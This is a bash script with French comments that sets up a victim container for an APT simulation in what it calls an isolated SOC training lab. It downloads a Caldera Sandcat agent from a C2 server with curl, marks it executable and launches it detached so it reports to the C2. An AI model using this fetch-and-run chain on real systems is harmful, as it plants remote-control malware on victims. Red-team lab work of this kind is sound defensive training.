#!/usr/bin/env bash
# Préparation de la victime host4 pour le scénario APT.
#
# À lancer simplement depuis l'hôte (racine du dépôt) :
#
#   ./scripts/attaque/apt-victim-setup.sh
#
# Le script se réinjecte lui-même dans le conteneur de la victime via
# « docker exec » ; il reste aussi compatible avec l'ancien usage
# (docker exec -i secres-soc-host4 bash -s < scripts/attaque/apt-victim-setup.sh).
#
# Étapes modélisées :
#   1. récupération de l'agent Sandcat depuis le serveur C2 distant
#      (= téléchargement de la charge utile du phishing / « malware ») ;
#   2. exécution de l'agent, qui prend contact avec le C2 (Command & Control).
#
# NB : les fausses données sensibles (/opt/donnees-sensibles) sont désormais
# générées au démarrage de chaque conteneur host (image host), et non plus par
# ce script : elles existent sur tous les postes AVANT la compromission.
#
# Aucune donnée réelle : contenu factice, laboratoire isolé.
set -euo pipefail

# --- Configuration ---
readonly VICTIM_HOST="host4"               # nom d'hôte attendu à l'intérieur du conteneur
readonly VICTIM_CTR="secres-soc-host4"     # nom du conteneur côté hôte (préfixe-labo-noeud)
# C2_SERVER surchargeable par l'environnement pour la démo du C2 chiffré :
#   C2_SERVER=https://203.0.113.50:8443 ./scripts/attaque/apt-victim-setup.sh
# HTTP (8888) par défaut : conserve la détection par URI (balise/exfil) et donc
# les réponses actives. HTTPS (8443) illustre le canal chiffré (détecté par TLS).
C2_SERVER="${C2_SERVER:-http://203.0.113.50:8888}"
AGENT_GROUP="${AGENT_GROUP:-red}"
readonly AGENT_PATH="/tmp/sandcat"

refuse() { echo "REFUS : $1" >&2; exit 2; }

# --- Réinjection automatique dans la victime ---
# Si l'on n'est pas déjà à l'intérieur de host4, on relance ce même script dans
# le conteneur via docker exec. À l'intérieur, uname vaut "host4" : on saute ce
# bloc et on exécute directement la charge utile ci-dessous.
if [ "$(uname -n)" != "$VICTIM_HOST" ]; then
    command -v docker >/dev/null 2>&1 \
        || refuse "à lancer depuis l'hôte (docker requis) ou à l'intérieur de $VICTIM_HOST."
    docker inspect "$VICTIM_CTR" >/dev/null 2>&1 \
        || refuse "conteneur $VICTIM_CTR introuvable (le labo est-il démarré ?)."
    echo "Hôte détecté : injection du scénario dans $VICTIM_CTR via docker exec..."
    # On propage la cible C2 et le groupe à l'intérieur du conteneur (le script
    # se relit lui-même depuis stdin, l'environnement ne suit pas sans -e).
    exec docker exec -e "C2_SERVER=$C2_SERVER" -e "AGENT_GROUP=$AGENT_GROUP" \
        -i "$VICTIM_CTR" bash -s < "$0"
fi

echo "[1/2] Récupération de l'agent depuis le C2 ($C2_SERVER)"
# Idempotence : arrêter un agent déjà lancé (sinon le binaire reste « Text file
# busy » et ne peut pas être réécrit), puis supprimer l'ancien binaire.
pkill -f "$AGENT_PATH" 2>/dev/null || true
sleep 1
rm -f "$AGENT_PATH" 2>/dev/null || true
# Modélise l'ouverture d'une pièce jointe de phishing qui télécharge la charge.
curl -s -k -X POST \
    -H "file:sandcat.go" \
    -H "platform:linux" \
    "$C2_SERVER/file/download" > "$AGENT_PATH"
chmod +x "$AGENT_PATH"
if [ ! -s "$AGENT_PATH" ]; then
    refuse "agent vide : le serveur C2 est-il démarré et joignable depuis host4 ?"
fi

echo "[2/2] Exécution de l'agent (prise de contact avec le C2, groupe '$AGENT_GROUP')"
setsid nohup "$AGENT_PATH" -server "$C2_SERVER" -group "$AGENT_GROUP" \
    > /tmp/sandcat.log 2>&1 &
sleep 2
echo "Agent lancé (PID $!). Journal : /tmp/sandcat.log"
echo "Vérifiez l'enregistrement de l'agent dans l'interface Caldera ou via l'API."
